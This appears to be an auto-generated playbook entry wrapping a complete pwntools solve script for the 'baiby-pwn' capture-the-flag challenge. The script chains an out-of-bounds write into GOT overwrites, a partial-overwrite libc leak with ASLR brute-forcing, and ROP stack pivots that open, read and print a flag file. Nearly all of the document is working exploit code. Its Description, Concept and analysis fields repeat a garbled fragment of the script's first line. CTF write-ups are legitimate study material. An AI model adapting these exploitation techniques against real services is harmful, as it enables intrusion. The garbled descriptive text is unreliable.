# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B8CF4F7D37530B82`
> Repository: silentzer0/BlackHat-MEA-Quals-2026-Writeups
> Original path: pwn/baiby-pwn/solution/solve.py
> Source: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/baiby-pwn/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env python3 Non-PIE executable addresses.

## Concept

!/usr/bin/env python3 Non-PIE executable addresses.

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- binary_exploitation
- Python

## Tools

python, pwntools, checksec, file

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 Non-PIE executable addresses.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
#!/usr/bin/env python3
from pwn import *
import re
import sys

context.binary = ELF("./baiby-pwn", checksec=False)
context.arch = "amd64"
context.log_level = "debug" if args.DEBUG else "info"

HOST = args.HOST or "tcp.flagyard.com"
PORT = int(args.PORT or 25251)
MAX_TRIES = int(args.TRIES or 64)

# Non-PIE executable addresses.
ARR = 0x404080
STACK_CHK_GOT = 0x404000
SETBUF_GOT = 0x404008
MEMSET_GOT = 0x404010
READ_GOT = 0x404018
ATOL_GOT = 0x404020
DATA_START = 0x404028
STDOUT_COPY = 0x404040
STDIN_COPY = 0x404050
STDERR_COPY = 0x404060

GETVAL_RAW7 = 0x4011DD
MAIN = 0x401211
MAIN_STDERR = 0x401245
ENDBR_RET = 0x401100

# Ubuntu 24.04 libc6 2.39-0ubuntu8.7, build-id
# 8e9fd827446c24067541ac5390e6f527fb5947bb.
LIBC = {
    "atol": 0x46680,
    "exit": 0x47BA0,
    "vprintf": 0x82850,
    "gets": 0x87080,
    "read": 0x11BA80,
    "open": 0x11B150,
    "write": 0x11C590,
    "stdin": 0x2038E0,       # _IO_2_1_stdin_
    "ret": 0x2882F,
    "pop_rdi": 0x10F78B,
    "pop_rsi_r15": 0x10F789,
    "pop_rdx_leave": 0x981AD,
}

PATH_ADDR = 0x404300
CHAIN1 = 0x404200
CHAIN2 = 0x404280
OUTBUF = 0x404500

REMOTE_FLAG_PATH = b"/flag-<REDACTED_HASH>.txt\0"
LOCAL_FLAG_PATH = b"./local-flag.txt\0"
FLAG_RE = re.compile(rb"BHFlagY\{[^}\r\n]+\}")

class Retry(Exception):
    pass

def field(value):
    data = value if isinstance(value, bytes) else str(value).encode()
    if len(data) > 7:
        raise ValueError(f"getval field is too long: {data!r}")
    return data.ljust(7, b"\0")

def arr_index(address):
    delta = address - ARR
    if delta % 8:
        raise ValueError(f"unaligned direct OOB target: {address:#x}")
    return delta // 8

def menu_write(io, index, value):
    """The original signed arr[index] = value primitive."""
    io.send(field(1) + field(index) + field(value))

def oob_write(io, address, value):
    menu_write(io, arr_index(address), value)

def raw7(io, address, data):
    """Perform one exact 7-byte write and return to the parent main loop."""
    data = data.ljust(7, b"\0")[:7]
    oob_write(io, STDIN_COPY, address)
    oob_write(io, SETBUF_GOT, GETVAL_RAW7)
    io.send(field(2) + data)

def write_blob(io, address, data):
    for offset in range(0, len(data), 7):
        raw7(io, address + offset, data[offset:offset + 7])

def start():
    if args.LOCAL:
        loader = "./exact-libc/ld-linux-x86-64.so.2"
        return process([loader, "--library-path", "./exact-libc", "./baiby-pwn"])
    return remote(HOST, PORT, timeout=30)

def install_raw7_primitive(io):
    # Resolving setbuf/read/atol has already happened in main's prologue.
    oob_write(io, MEMSET_GOT, MAIN)
    oob_write(io, DATA_START, READ_GOT)
    oob_write(io, STDIN_COPY, ATOL_GOT)
    oob_write(io, SETBUF_GOT, GETVAL_RAW7)

def leak_libc(io, base_low24):
    """
    Turn atol into vprintf with a real 3-byte partial overwrite.

    RSI still points at ATOL_GOT.  ATOL_GOT itself is used as a fake va_list;
    its overflow_arg_area field is DATA_START, which points at READ_GOT.
    Thus 2%1$p both selects menu item 2 and prints the resolved read pointer.
    """
    install_raw7_primitive(io)
    io.send(field(b"2%1$p"))

    # Keep the following three bytes in their own socket/pipe read.  This is
    # the only intentionally short read in the exploit.
    sleep(0.12 if not args.LOCAL else 0.06)
    vprintf_low24 = (base_low24 + LIBC["vprintf"]) & 0xFFFFFF
    io.send(p32(vprintf_low24)[:3])

    try:
        leaked_text = io.recvregex(br"20x[0-9a-fA-F]{12}", timeout=2.5)
    except EOFError as exc:
        raise Retry("wrong vprintf low-24 candidate") from exc
    match = re.search(rb"20x([0-9a-fA-F]{12})", leaked_text or b"")
    if not match:
        raise Retry("vprintf candidate produced no read leak")

    leaked_read = int(match.group(1), 16)
    libc_base = leaked_read - LIBC["read"]
    if not (0x700000000000 <= libc_base < 0x800000000000):
        raise Retry(f"non-libc-looking leak {leaked_read:#x}")
    if libc_base & 0xFFF:
        raise Retry(f"libc is not page aligned: {libc_base:#x}")
    if (libc_base & 0xFFFFFF) != base_low24:
        raise Retry("candidate and leaked libc base disagree")

    # With atol=vprintf, a two-byte literal prints two bytes and returns 2,
    # selecting the recursive-main path once more.  That path supplies a
    # full seven-byte libc pointer and restores the ordinary numeric parser.
    io.send(b"AA")
    try:
        echoed = io.recvuntil(b"AA", timeout=2.5)
    except EOFError as exc:
        raise Retry("lost process while restoring atol") from exc
    if not echoed.endswith(b"AA"):
        raise Retry("vprintf did not return menu choice 2")
    io.send(p64(libc_base + LIBC["atol"])[:7])
    return libc_base

def stage_orw(io, libc_base, flag_path):
    """Place the path and two small ROP stack-pivot blocks in writable BSS."""
    ret = libc_base + LIBC["ret"]
    pop_rdi = libc_base + LIBC["pop_rdi"]
    pop_rsi = libc_base + LIBC["pop_rsi_r15"]
    pop_rdx_leave = libc_base + LIBC["pop_rdx_leave"]

    write_blob(io, PATH_ADDR, flag_path)

    # pop rdx ; leave ; ret pivots through CHAIN1, calls read(3, OUTBUF,
    # 0x100), then pivots through CHAIN2 for write(1, OUTBUF, 0x100).
    chain1 = flat(
        CHAIN2,
        ret,
        libc_base + LIBC["read"],
        pop_rdi, 1,
        pop_rsi, OUTBUF, 0,
        pop_rdx_leave, 0x100,
    )
    # write() preserves rsi/rdx across the syscall, so repeating the call with
    # rdi=0 costs two words.  Jails hand the same socket to fd 0/1/2, but if
    # only one of them is wired up this still reaches the client.
    chain2 = flat(
        0,
        ret,
        libc_base + LIBC["write"],
        pop_rdi, 0,
        libc_base + LIBC["write"],
        libc_base + LIBC["exit"],
    )
    write_blob(io, CHAIN1, chain1)
    write_blob(io, CHAIN2, chain2)

    # raw7 normally makes stdin point at its destination.  gets uses libc's
    # stdin FILE object, so restore the executable's stdin COPY relocation.
    raw7(io, STDIN_COPY, p64(libc_base + LIBC["stdin"])[:7])

def open_read_write(io, libc_base, flag_path):
    stage_orw(io, libc_base, flag_path)

    pop_rdi = libc_base + LIBC["pop_rdi"]
    pop_rsi = libc_base + LIBC["pop_rsi_r15"]
    pop_rdx_leave = libc_base + LIBC["pop_rdx_leave"]

    # gets writes at rbp-0x10.  The first 16 bytes cover main's locals,
    # followed by saved RBP (the first pivot) and saved RIP.
    payload = b"A" * 16 + p64(CHAIN1) + flat(
        pop_rdi, PATH_ADDR,
        pop_rsi, 0, 0,
        libc_base + LIBC["open"],
        pop_rdi, 3,
        pop_rsi, OUTBUF, 0,
        pop_rdx_leave, 0x100,
    )
    if b"\n" in payload:
        raise Retry("ASLR put a newline in the gets ROP payload")

    # Enter at main's stderr setbuf call.  This gives libc calls correct ABI
    # alignment while leaving stdin/stdout FILE pointers intact.  Redirect a
    # failed canary check through an ENDBR+ret so leave;ret reaches the chain.
    oob_write(io, STACK_CHK_GOT, ENDBR_RET)
    oob_write(io, MEMSET_GOT, MAIN_STDERR)
    oob_write(io, STDERR_COPY, ATOL_GOT)
    oob_write(io, SETBUF_GOT, GETVAL_RAW7)
    io.send(
        field(2)
        + p64(libc_base + LIBC["gets"])[:7]
        + payload
        + b"\n"
    )

    try:
        result = io.recvregex(FLAG_RE, timeout=12)
    except EOFError as exc:
        raise Retry("ORW chain exited without a flag") from exc
    match = FLAG_RE.search(result or b"")
    if not match:
        raise Retry("ORW chain produced no flag")
    return match.group(0)

def exploit_once(base_low24):
    io = start()
    try:
        libc_base = leak_libc(io, base_low24)
        log.success(f"libc base: {libc_base:#x}")
        path = LOCAL_FLAG_PATH if args.LOCAL else REMOTE_FLAG_PATH
        flag = open_read_write(io, libc_base, path)
        return io, flag
    except Exception:
        io.close()
        raise

def main():
    # Noble's libc is loaded at a 2 MiB boundary.  A 3-byte overwrite therefore
    # has only eight possible low-24 values; every failed guess gets a fresh
    # process/connection automatically.
    candidates = list(range(0, 0x1000000, 0x200000))
    last_error = None
    for attempt in range(1, MAX_TRIES + 1):
        candidate = candidates[(attempt - 1) % len(candidates)]
        log.info(
            f"attempt {attempt}/{MAX_TRIES}: "
            f"libc low24 candidate {candidate:#08x}"
        )
        try:
            io, flag = exploit_once(candidate)
            print(f"[+] FLAG: {flag.decode()}")
            io.close()
            return
        except (Retry, EOFError, PwnlibException, OSError, ValueError) as exc:
            last_error = exc
            log.warning(str(exc))
        except KeyboardInterrupt:
            raise
        except Exception as exc:
            last_error = exc
            log.warning(f"attempt failed: {exc!r}")

    log.failure(f"all attempts failed; last error: {last_error}")
    sys.exit(1)

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `silentzer0/BlackHat-MEA-Quals-2026-Writeups`
- Path: `pwn/baiby-pwn/solution/solve.py`
- Commit: `5d4a24c41fa92d292ebdf54de5c030b1b0e54f78`
- URL: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/baiby-pwn/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
